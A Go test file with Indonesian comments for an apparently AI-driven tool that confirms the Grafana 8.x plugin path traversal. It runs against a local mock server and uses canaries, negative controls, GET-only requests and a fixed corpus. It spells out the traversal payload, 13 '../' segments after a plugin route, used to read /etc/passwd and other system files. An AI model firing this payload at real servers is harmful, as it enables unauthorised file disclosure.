package tools

// Test grafana_path_traversal: fixture adalah "Grafana 8.x mini" di atas
// httptest yang BENAR-BENAR menyajikan rute plugin statis, MENOLAK file
// di luar folder plugin kecuali path traversal yang tepat dikirim, dan
// mengembalikan isi file yang membawa canary per-run — canary TIDAK
// PERNAH ada di request, jadi server yang meng-echo path tidak bisa
// memproduksinya.
//
// Yang dikunci: konfirmasi diferensial (baseline plugin.json → kontrol
// path-tidak-ada → traversal 200 + signature → verifikasi lewat id plugin
// kedua dengan isi identik + kontrol ulang), penolakan target patched,
// penolakan target tanpa rute plugin, penolakan kontrol yang bocor
// (respons tidak bergantung path), penolakan isi file yang salah, SPA
// shell/HTML, status non-2xx berisi konten benar, hit yang tidak
// tereproduksi, determinisme 12 run, cap >= pass penuh, korpus tetap
// (model tidak bisa memilih file), tidak ada kredensial/POST, dan IPv6.

import (
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"

	"agent1337/internal/registry"
)

// ---------------------------------------------------------------------------
// Fixture: Grafana 8.x mini
// ---------------------------------------------------------------------------

type grafanaTestConfig struct {
	patched       bool // traversal 404: versi fixed
	noPluginRoute bool // plugin.json 404 untuk semua id korpus
	baselineNoID  bool // plugin.json 200 tanpa field id
	baseline500   bool // plugin.json berisi JSON valid tetapi status 500
	controlLeak   bool // path-tidak-ada juga mengembalikan isi file
	wrongFile     bool // traversal 200 tetapi isi bukan file yang diminta
	htmlShell     bool // semua request → 200 HTML SPA
	readStatus500 bool // traversal 500 dengan isi file yang benar
	firstRead500  bool // pembacaan PERTAMA 500, sisanya 200 (gerbang status)
	verifyDrift   bool // pembacaan KEDUA file mengembalikan isi berbeda
	verifyMissing bool // id plugin kedua 404 → fallback re-read
	recontrolLeak bool // kontrol KEDUA (setelah hit) ikut terbuka
}

type grafanaTestReq struct {
	method  string
	path    string
	cookies []string
}

type grafanaTestState struct {
	mu       sync.Mutex
	requests []grafanaTestReq
	reads    map[string]int // per file: jumlah pembacaan yang dilayani
	controls int            // jumlah request kontrol path-tidak-ada
}

func grafanaTestHandler(cfg grafanaTestConfig, st *grafanaTestState, canary string) http.Handler {
	// Isi file "sistem" dengan canary per-run. Signature yang diperiksa
	// tool harus tetap terpenuhi.
	files := map[string]string{
		"/etc/passwd": "root:x:0:0:" + canary + ":/root:/bin/bash\n" +
			"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n",
		"/etc/os-release": "NAME=\"Agent1337\"\nPRETTY_NAME=\"Agent1337 " + canary + "\"\n",
		"/etc/hosts":      "127.0.0.1 localhost " + canary + "\n::1 localhost\n",
		"/etc/hostname":   canary + ".agent1337.test\n",
	}
	pluginJSON := func(id string) string {
		return `{"type":"panel","name":"Panel ` + id + `","id":"` + id + `"}`
	}
	known := func(id string) bool {
		for _, p := range grafanaPluginIDs {
			if p == id {
				return true
			}
		}
		return false
	}
	// primary: id pertama yang tersedia. Fixture meniru stock Grafana,
	// jadi alertlist selalu ada kecuali noPluginRoute.
	const primary = "alertlist"

	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var cookies []string
		for _, c := range r.Cookies() {
			cookies = append(cookies, c.Name+"="+c.Value)
		}
		st.mu.Lock()
		st.requests = append(st.requests, grafanaTestReq{method: r.Method, path: r.URL.Path, cookies: cookies})
		st.mu.Unlock()

		if cfg.htmlShell {
			w.Header().Set("Content-Type", "text/html")
			fmt.Fprint(w, `<html><body><div id="reactRoot">Grafana</div></body></html>`)
			return
		}

		rest, ok := strings.CutPrefix(r.URL.Path, "/public/plugins/")
		if !ok {
			http.NotFound(w, r)
			return
		}
		id, tail, _ := strings.Cut(rest, "/")

		if tail == "plugin.json" {
			if cfg.noPluginRoute || !known(id) {
				w.Header().Set("Content-Type", "application/json")
				w.WriteHeader(http.StatusNotFound)
				fmt.Fprint(w, `{"message":"Plugin not found"}`)
				return
			}
			w.Header().Set("Content-Type", "application/json")
			if cfg.baselineNoID {
				fmt.Fprintf(w, `{"type":"panel","name":"Panel %s"}`, id)
				return
			}
			if cfg.baseline500 {
				w.WriteHeader(http.StatusInternalServerError)
			}
			fmt.Fprint(w, pluginJSON(id))
			return
		}

		// Sisa path: deretan `../` lalu path file. Fixture hanya
		// menyajikan file korpus; selain itu 404 seperti Grafana asli.
		file := ""
		if i := strings.LastIndex(tail, "../"); i >= 0 {
			file = "/" + tail[i+3:]
		}
		content, isCorpus := files[file]
		if !isCorpus {
			// Kontrol path-tidak-ada. controlLeak: selalu bocor (respons
			// tidak bergantung path). recontrolLeak: hanya kontrol KEDUA
			// yang bocor, jadi hit pertama lolos semua gerbang.
			st.mu.Lock()
			st.controls++
			n := st.controls
			st.mu.Unlock()
			if cfg.controlLeak || (cfg.recontrolLeak && n > 1) {
				w.Header().Set("Content-Type", "text/plain; charset=utf-8")
				fmt.Fprint(w, files["/etc/passwd"])
				return
			}
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusNotFound)
			fmt.Fprint(w, `{"message":"Plugin file not found"}`)
			return
		}

		if cfg.patched {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusNotFound)
			fmt.Fprint(w, `{"message":"Plugin file not found"}`)
			return
		}

		st.mu.Lock()
		if st.reads == nil {
			st.reads = map[string]int{}
		}
		st.reads[file]++
		n := st.reads[file]
		st.mu.Unlock()

		switch {
		case cfg.wrongFile:
			content = "totally different content, no signature here"
		case cfg.verifyDrift && n > 1:
			// Pembacaan kedua (verifikasi lewat id plugin lain ATAU
			// fallback re-read) mengembalikan isi berbeda.
			content = strings.Replace(content, canary, "drifted-content", 1)
		case cfg.verifyMissing && id != primary:
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusNotFound)
			fmt.Fprint(w, `{"message":"Plugin file not found"}`)
			return
		}

		if cfg.readStatus500 || (cfg.firstRead500 && n == 1) {
			w.Header().Set("Content-Type", "text/plain; charset=utf-8")
			w.WriteHeader(http.StatusInternalServerError)
			fmt.Fprint(w, content)
			return
		}

		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		fmt.Fprint(w, content)
	})
}

// grafanaTestRun menjalankan tool terhadap fixture. Canary dikembalikan
// supaya test bisa membuktikan bahwa yang terbaca adalah ISI FILE
// (canary tidak pernah dikirim di request).
func grafanaTestRun(t *testing.T, cfg grafanaTestConfig) (registry.Output, *grafanaTestState, *collectEmitter, string, string) {
	t.Helper()
	canary := exploitToken()
	st := &grafanaTestState{}
	srv := httptest.NewServer(grafanaTestHandler(cfg, st, canary))
	t.Cleanup(srv.Close)
	out, dir, em := exploitRun(t, GrafanaPathTraversal(), map[string]any{
		"targets": []string{srv.URL}, "timeout_ms": int64(5000),
	})
	return out, st, em, dir, canary
}

// ---------------------------------------------------------------------------
// Konfirmasi
// ---------------------------------------------------------------------------

func TestGrafanaConfirmed(t *testing.T) {
	out, st, em, dir, canary := grafanaTestRun(t, grafanaTestConfig{})

	if em.counter["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (counter=%v)", em.counter["confirmed"], em.counter)
	}
	if em.counter["file_read"] != 1 {
		t.Fatalf("file_read = %d, ingin 1", em.counter["file_read"])
	}
	if em.counter["plugin_baseline"] != 1 || em.counter["control_closed"] != 1 {
		t.Fatalf("plugin_baseline=%d control_closed=%d, ingin 1/1 (counter=%v)",
			em.counter["plugin_baseline"], em.counter["control_closed"], em.counter)
	}
	if em.counter["control_leak"] != 0 || em.counter["unverified_hits"] != 0 || em.counter["errors"] != 0 {
		t.Fatalf("counter negatif tidak nol: %v", em.counter)
	}

	var confirmed, read registry.Row
	for _, r := range em.rows {
		switch r.State {
		case "confirmed":
			confirmed = r
		case "file_read":
			read = r
		}
	}
	if confirmed.State == "" || read.State == "" {
		t.Fatalf("rows tidak lengkap: %+v", em.rows)
	}
	if !strings.Contains(confirmed.Detail, "/etc/passwd") || !strings.Contains(confirmed.Detail, "alertlist") {
		t.Fatalf("detail konfirmasi tidak informatif: %q", confirmed.Detail)
	}
	// Verifikasi lewat id plugin KEDUA (graph), bukan id yang sama.
	if !strings.Contains(confirmed.Extra, `"verify_plugin":"graph"`) {
		t.Fatalf("verifikasi tidak memakai id plugin kedua: %s", confirmed.Extra)
	}
	// Canary hanya ada di ISI FILE, bukan di request — bukti pembacaan
	// yang sebenarnya, bukan echo.
	if !strings.Contains(read.Detail, canary) {
		t.Fatalf("isi file tidak memuat canary per-run: %q", read.Detail)
	}
	if !strings.Contains(read.Detail, "root:x:0:0:") {
		t.Fatalf("isi file tidak memuat signature passwd: %q", read.Detail)
	}

	if len(out.Artifacts) != 1 {
		t.Fatalf("artifact = %d, ingin 1", len(out.Artifacts))
	}
	line := readFileString(t, filepath.Join(dir, "grafana_path_traversal.jsonl"))
	if !strings.Contains(line, `"state":"confirmed"`) || !strings.Contains(line, `"file":"/etc/passwd"`) {
		t.Fatalf("jsonl tidak memuat hasil konfirmasi: %s", line)
	}
	if !strings.Contains(line, canary) {
		t.Fatalf("jsonl tidak memuat canary dari isi file: %s", line)
	}

	// Baseline plugin.json, kontrol, dan traversal harus sama-sama
	// terlihat di trafik — dengan urutan deterministik.
	var sawBaseline, sawControl, sawRead bool
	for _, r := range st.requests {
		switch {
		case r.path == "/public/plugins/alertlist/plugin.json":
			sawBaseline = true
		case strings.Contains(r.path, "/public/plugins/alertlist/") && strings.HasSuffix(r.path, ".nope"):
			sawControl = true
		case strings.HasSuffix(r.path, "/etc/passwd") && strings.Contains(r.path, "../"):
			sawRead = true
		}
	}
	if !sawBaseline || !sawControl || !sawRead {
		t.Fatalf("trafik tidak lengkap: %+v", st.requests)
	}
}

func TestGrafanaPatchedNotConfirmed(t *testing.T) {
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{patched: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("target patched dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["patched"] != 1 {
		t.Fatalf("patched = %d, ingin 1 (counter=%v)", em.counter["patched"], em.counter)
	}
	if len(em.rows) != 0 {
		t.Fatalf("target patched menghasilkan rows: %+v", em.rows)
	}
}

func TestGrafanaNoPluginRouteNotClaimed(t *testing.T) {
	_, st, em, _, _ := grafanaTestRun(t, grafanaTestConfig{noPluginRoute: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("target tanpa rute plugin dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["plugin_baseline"] != 0 {
		t.Fatalf("plugin_baseline = %d, ingin 0", em.counter["plugin_baseline"])
	}
	// Tanpa baseline, tidak ada traversal yang boleh dikirim: tool tidak
	// menembak payload ke target yang bukan Grafana.
	for _, r := range st.requests {
		if strings.Contains(r.path, "../") {
			t.Fatalf("traversal dikirim tanpa baseline: %+v", st.requests)
		}
	}
}

func TestGrafanaBaselineWithoutIDNotClaimed(t *testing.T) {
	// plugin.json 200 tetapi bukan metadata plugin (tidak ada id):
	// halaman generik tidak boleh dianggap baseline sah.
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{baselineNoID: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("baseline tanpa id dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["plugin_baseline"] != 0 {
		t.Fatalf("plugin_baseline = %d, ingin 0", em.counter["plugin_baseline"])
	}
}

func TestGrafanaBaselineStatusGate(t *testing.T) {
	// plugin.json berisi JSON yang benar tetapi status 500: baseline
	// bukan bukti rute plugin tersedia.
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{baseline500: true})
	if em.counter["plugin_baseline"] != 0 {
		t.Fatalf("plugin_baseline = %d, ingin 0 (counter=%v)", em.counter["plugin_baseline"], em.counter)
	}
	if em.counter["confirmed"] != 0 {
		t.Fatalf("baseline 500 dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestGrafanaHTMLWithSignatureRejected(t *testing.T) {
	// Halaman HTML yang kebetulan memuat token signature (mis. halaman
	// error Grafana yang menyebut 127.0.0.1) tidak boleh dianggap isi
	// file. Objek JSON error juga tidak.
	hosts := grafanaFiles[2]
	if _, ok := grafanaFileContent(`<html><body>localhost 127.0.0.1</body></html>`, hosts); ok {
		t.Fatal("HTML ber-signature diterima sebagai isi file")
	}
	if _, ok := grafanaFileContent(`{"hosts":"localhost 127.0.0.1"}`, hosts); ok {
		t.Fatal("JSON ber-signature diterima sebagai isi file")
	}
}

func TestGrafanaControlLeakNotClaimed(t *testing.T) {
	// Kontrol path-tidak-ada mengembalikan isi file: respons tidak
	// bergantung pada path, jadi "traversal" tidak bisa dibuktikan.
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{controlLeak: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("kontrol bocor dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["control_leak"] != 1 {
		t.Fatalf("control_leak = %d, ingin 1 (counter=%v)", em.counter["control_leak"], em.counter)
	}
	if len(em.rows) != 0 {
		t.Fatalf("kontrol bocor menghasilkan rows: %+v", em.rows)
	}
}

func TestGrafanaWrongFileContentRejected(t *testing.T) {
	// 200, tetapi isinya bukan file yang diminta: signature harus
	// menolak (kalau tidak, server yang menyajikan konten generik akan
	// dianggap membocorkan file).
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{wrongFile: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("isi file yang salah dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestGrafanaHTMLShellNotConfirmed(t *testing.T) {
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{htmlShell: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("SPA shell dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestGrafanaStatusGate(t *testing.T) {
	// 500 dengan isi file yang BENAR tetap bukan bukti: status adalah
	// gerbang, bukan hiasan.
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{readStatus500: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("status 500 berisi konten benar dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestGrafanaFirstReadStatusGate(t *testing.T) {
	// Hanya pembacaan PERTAMA yang 500 (berisi konten benar); verifikasi
	// dan re-read 200. Tanpa gerbang status pada pembacaan pertama, hit
	// ini akan lolos lewat verifikasi.
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{firstRead500: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("pembacaan pertama 500 dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["traversal_hits"] != 0 {
		t.Fatalf("traversal_hits = %d, ingin 0 (counter=%v)", em.counter["traversal_hits"], em.counter)
	}
}

func TestGrafanaVerifyDriftNotConfirmed(t *testing.T) {
	// Titik masuk kedua mengembalikan isi BERBEDA: hit tidak tereproduksi.
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{verifyDrift: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("isi yang bergeser dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["unverified_hits"] == 0 {
		t.Fatalf("unverified_hits tidak dihitung (counter=%v)", em.counter)
	}
}

func TestGrafanaVerifyMissingFallsBackToReread(t *testing.T) {
	// Id plugin kedua tidak tersedia: verifikasi jatuh ke re-read pada id
	// utama, dan itu tetap harus identik. Instalasi dengan plugin yang
	// dipangkas tidak boleh kehilangan konfirmasi yang sah.
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{verifyMissing: true})
	if em.counter["confirmed"] != 1 {
		t.Fatalf("fallback re-read tidak mengonfirmasi (counter=%v)", em.counter)
	}
	for _, r := range em.rows {
		if r.State == "confirmed" && !strings.Contains(r.Extra, `"verify_plugin":"alertlist"`) {
			t.Fatalf("fallback tidak tercatat pada id utama: %s", r.Extra)
		}
	}
}

func TestGrafanaRecontrolLeakNotConfirmed(t *testing.T) {
	// Kontrol yang diulang setelah hit ikut terbuka: mekanisme tidak
	// konsisten, jadi hit tidak boleh dilaporkan.
	_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{recontrolLeak: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("kontrol ulang bocor dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["unverified_hits"] == 0 {
		t.Fatalf("unverified_hits tidak dihitung (counter=%v)", em.counter)
	}
}

// ---------------------------------------------------------------------------
// Determinisme, cap, korpus
// ---------------------------------------------------------------------------

func TestGrafanaDeterministicAcrossRuns(t *testing.T) {
	type sig struct {
		state string
		file  string
		rows  int
	}
	var first sig
	for i := 0; i < 12; i++ {
		_, _, em, _, _ := grafanaTestRun(t, grafanaTestConfig{})
		var confirmed registry.Row
		for _, r := range em.rows {
			if r.State == "confirmed" {
				confirmed = r
			}
		}
		got := sig{
			state: fmt.Sprint(em.counter["confirmed"]),
			file:  confirmed.Detail,
			rows:  len(em.rows),
		}
		if i == 0 {
			first = got
			continue
		}
		if got.state != first.state || got.rows != first.rows || got.file != first.file {
			t.Fatalf("run %d tidak deterministik:\n got=%+v\nwant=%+v", i, got, first)
		}
	}
}

func TestGrafanaCapCoversFullPass(t *testing.T) {
	// Pass penuh tanpa hit: baseline (maks 3 id) + kontrol + tiap file +
	// verifikasi (id kedua atau re-read) + kontrol ulang.
	want := 3 + 1 + len(grafanaFiles) + 2 + 1
	if grafanaMaxReqPerTarget < want {
		t.Fatalf("cap %d < biaya pass penuh %d", grafanaMaxReqPerTarget, want)
	}
}

func TestGrafanaRespectsCap(t *testing.T) {
	// Pass penuh pada target yang traversal-nya ditolak harus tetap
	// berada di dalam cap: baseline 1 + kontrol 1 + 4 file.
	_, st, _, _, _ := grafanaTestRun(t, grafanaTestConfig{patched: true})
	if len(st.requests) > grafanaMaxReqPerTarget {
		t.Fatalf("request %d > cap %d", len(st.requests), grafanaMaxReqPerTarget)
	}
}

func TestGrafanaOnlyFixedCorpus(t *testing.T) {
	// Model tidak punya jalur menyebut file: yang dikirim hanya path
	// korpus. Assert ini mengunci kontrak "LLM proposes, Go disposes".
	_, st, _, _, _ := grafanaTestRun(t, grafanaTestConfig{})
	allowed := map[string]bool{}
	for _, f := range grafanaFiles {
		allowed[f.path] = true
	}
	for _, r := range st.requests {
		if !strings.Contains(r.path, "../") {
			continue
		}
		if strings.HasSuffix(r.path, ".nope") {
			continue // kontrol negatif per-run
		}
		ok := false
		for p := range allowed {
			if strings.HasSuffix(r.path, p) {
				ok = true
				break
			}
		}
		if !ok {
			t.Fatalf("request traversal di luar korpus: %q", r.path)
		}
	}
}

func TestGrafanaTraversalURLShape(t *testing.T) {
	// Kedalaman traversal TETAP, dan path file tidak pernah di-escape
	// menjadi sesuatu yang lain.
	got := grafanaTraversalURL("http://h:3000", "alertlist", "/etc/passwd")
	want := "http://h:3000/public/plugins/alertlist/" + strings.Repeat("../", grafanaTraversalDepth) + "etc/passwd"
	if got != want {
		t.Fatalf("URL traversal = %q, ingin %q", got, want)
	}
	if grafanaTraversalDepth != 13 {
		t.Fatalf("kedalaman = %d, ingin 13 (sama dengan advisory)", grafanaTraversalDepth)
	}
}

func TestGrafanaNextPlugin(t *testing.T) {
	// Membungkus, dan tidak pernah mengembalikan id yang sama.
	for i, id := range grafanaPluginIDs {
		want := grafanaPluginIDs[(i+1)%len(grafanaPluginIDs)]
		if got := grafanaNextPlugin(id); got != want {
			t.Errorf("grafanaNextPlugin(%q) = %q, ingin %q", id, got, want)
		}
	}
	if got := grafanaNextPlugin("tidak-ada"); got != grafanaPluginIDs[0] {
		t.Errorf("id tak dikenal → %q, ingin %q", got, grafanaPluginIDs[0])
	}
}

func TestGrafanaPluginBaseline(t *testing.T) {
	cases := []struct {
		name   string
		status int
		body   string
		plugin string
		want   bool
	}{
		{"valid", 200, `{"type":"panel","name":"Alert list","id":"alertlist"}`, "alertlist", true},
		{"id cocok beda huruf", 200, `{"name":"X","id":"AlertList"}`, "alertlist", true},
		{"id tidak cocok", 200, `{"name":"X","id":"graph"}`, "alertlist", false},
		{"tanpa id", 200, `{"name":"X"}`, "alertlist", false},
		{"tanpa name", 200, `{"id":"alertlist"}`, "alertlist", false},
		{"bukan json", 200, `<html>login</html>`, "alertlist", false},
		{"404", 404, `{"message":"Plugin not found"}`, "alertlist", false},
		{"302", 302, "", "alertlist", false},
	}
	for _, tc := range cases {
		if got := grafanaPluginBaseline(tc.status, tc.body, tc.plugin); got != tc.want {
			t.Errorf("%s: grafanaPluginBaseline = %v, ingin %v", tc.name, got, tc.want)
		}
	}
}

func TestGrafanaFileContentSignatures(t *testing.T) {
	cases := []struct {
		path string
		body string
		want bool
	}{
		{"/etc/passwd", "root:x:0:0:root:/root:/bin/ash\n", true},
		{"/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n", true},
		{"/etc/passwd", `{"message":"Plugin file not found"}`, false},
		{"/etc/passwd", "<html><body>login</body></html>", false},
		{"/etc/os-release", "NAME=\"Alpine Linux\"\nID=alpine\nVERSION_ID=3.14.3\n", true},
		{"/etc/os-release", "ID=alpine\nVERSION_ID=3.14.3\n", true},
		{"/etc/os-release", "hello", false},
		{"/etc/hosts", "127.0.0.1\tlocalhost\n::1\tlocalhost\n", true},
		{"/etc/hosts", "127.0.0.1 localhost\n", true},
		{"/etc/hosts", "nothing here", false},
		{"/etc/hostname", "197a8dfe4c58\n", true},
		{"/etc/hostname", "web01.example.com\n", true},
		{"/etc/hostname", "Forbidden", false},
		{"/etc/hostname", "", false},
	}
	for _, tc := range cases {
		var f grafanaFile
		for _, cand := range grafanaFiles {
			if cand.path == tc.path {
				f = cand
				break
			}
		}
		if f.path == "" {
			t.Fatalf("path %q tidak ada di korpus", tc.path)
		}
		if _, got := grafanaFileContent(tc.body, f); got != tc.want {
			t.Errorf("grafanaFileContent(%q, %q) = %v, ingin %v", tc.path, tc.body, got, tc.want)
		}
	}
}

func TestGrafanaSignatureAny(t *testing.T) {
	// Kontrol negatif harus bisa menolak body yang bukan isi file.
	if grafanaSignatureAny(`{"message":"Plugin file not found"}`) {
		t.Error("body error JSON dianggap isi file")
	}
	if grafanaSignatureAny(`<html><body>Grafana</body></html>`) {
		t.Error("HTML dianggap isi file")
	}
	if !grafanaSignatureAny("root:x:0:0:root:/root:/bin/ash\n") {
		t.Error("passwd tidak dikenali")
	}
}

func TestGrafanaPreviewTruncated(t *testing.T) {
	long := strings.Repeat("a", grafanaPreviewLen+200)
	if got := len(grafanaPreview(long)); got > grafanaPreviewLen {
		t.Fatalf("preview %d > %d", got, grafanaPreviewLen)
	}
}

// ---------------------------------------------------------------------------
// Batas aman: tidak ada kredensial, POST, atau target kosong
// ---------------------------------------------------------------------------

func TestGrafanaDoesNotSendCredentialsOrPost(t *testing.T) {
	_, st, _, _, _ := grafanaTestRun(t, grafanaTestConfig{})
	for _, r := range st.requests {
		if r.method != http.MethodGet {
			t.Fatalf("method %s terkirim, hanya GET yang diizinkan", r.method)
		}
		if len(r.cookies) != 0 {
			t.Fatalf("cookie terkirim: %v", r.cookies)
		}
	}
}

func TestGrafanaMissingTarget(t *testing.T) {
	_, err := GrafanaPathTraversal().Run(testCtx(), registry.Input{Params: map[string]any{}}, &collectEmitter{})
	if err == nil {
		t.Fatal("targets kosong tidak menghasilkan error")
	}
}

func TestGrafanaIPv6Target(t *testing.T) {
	canary := exploitToken()
	st := &grafanaTestState{}
	srv := httptest.NewUnstartedServer(grafanaTestHandler(grafanaTestConfig{}, st, canary))
	ln, err := net.Listen("tcp6", "[::1]:0")
	if err != nil {
		t.Skipf("IPv6 tidak tersedia: %v", err)
	}
	srv.Listener = ln
	srv.Start()
	t.Cleanup(srv.Close)

	out, dir, em := exploitRun(t, GrafanaPathTraversal(), map[string]any{
		"targets": []string{srv.URL}, "timeout_ms": int64(5000),
	})
	_ = out
	_ = dir
	if em.counter["confirmed"] != 1 {
		t.Fatalf("IPv6 tidak dikonfirmasi (counter=%v)", em.counter)
	}
}

func TestGrafanaBadSchemeRejected(t *testing.T) {
	em := &collectEmitter{}
	_, err := GrafanaPathTraversal().Run(testCtx(), registry.Input{
		Params:  map[string]any{"targets": []string{"ftp://example.invalid"}, "timeout_ms": int64(500)},
		Workdir: t.TempDir(),
	}, em)
	if err == nil || !strings.Contains(err.Error(), "hanya http/https") {
		t.Fatalf("skema tidak didukung err = %v, ingin penolakan http/https", err)
	}
	if em.counter["errors"] != 0 || em.counter["confirmed"] != 0 {
		t.Fatalf("skema tidak didukung harus ditolak sebelum run (counter=%v)", em.counter)
	}
}

func TestGrafanaStripsTargetPath(t *testing.T) {
	// Path pada target diabaikan: rute plugin selalu root-relatif.
	if got := grafanaPluginURL("http://h:3000", "alertlist"); got != "http://h:3000/public/plugins/alertlist/plugin.json" {
		t.Fatalf("plugin URL = %q", got)
	}
}

func TestGrafanaOriginValidation(t *testing.T) {
	cases := []struct {
		in      string
		want    string
		wantErr bool
	}{
		{"http://h:3000", "http://h:3000", false},
		{"https://h", "https://h", false},
		{"HTTP://H:3000/path", "http://H:3000", false},
		{"ftp://h", "", true},
		{"", "", true},
		{"http://", "", true},
	}
	for _, tc := range cases {
		got, err := grafanaOrigin(tc.in)
		if (err != nil) != tc.wantErr {
			t.Errorf("grafanaOrigin(%q) err=%v, ingin err=%v", tc.in, err, tc.wantErr)
			continue
		}
		if !tc.wantErr && got != tc.want {
			t.Errorf("grafanaOrigin(%q) = %q, ingin %q", tc.in, got, tc.want)
		}
	}
}

// strconv dipakai di fixture untuk quote konten; jaga import tetap
// terpakai bila fixture berubah.
var _ = strconv.Quote
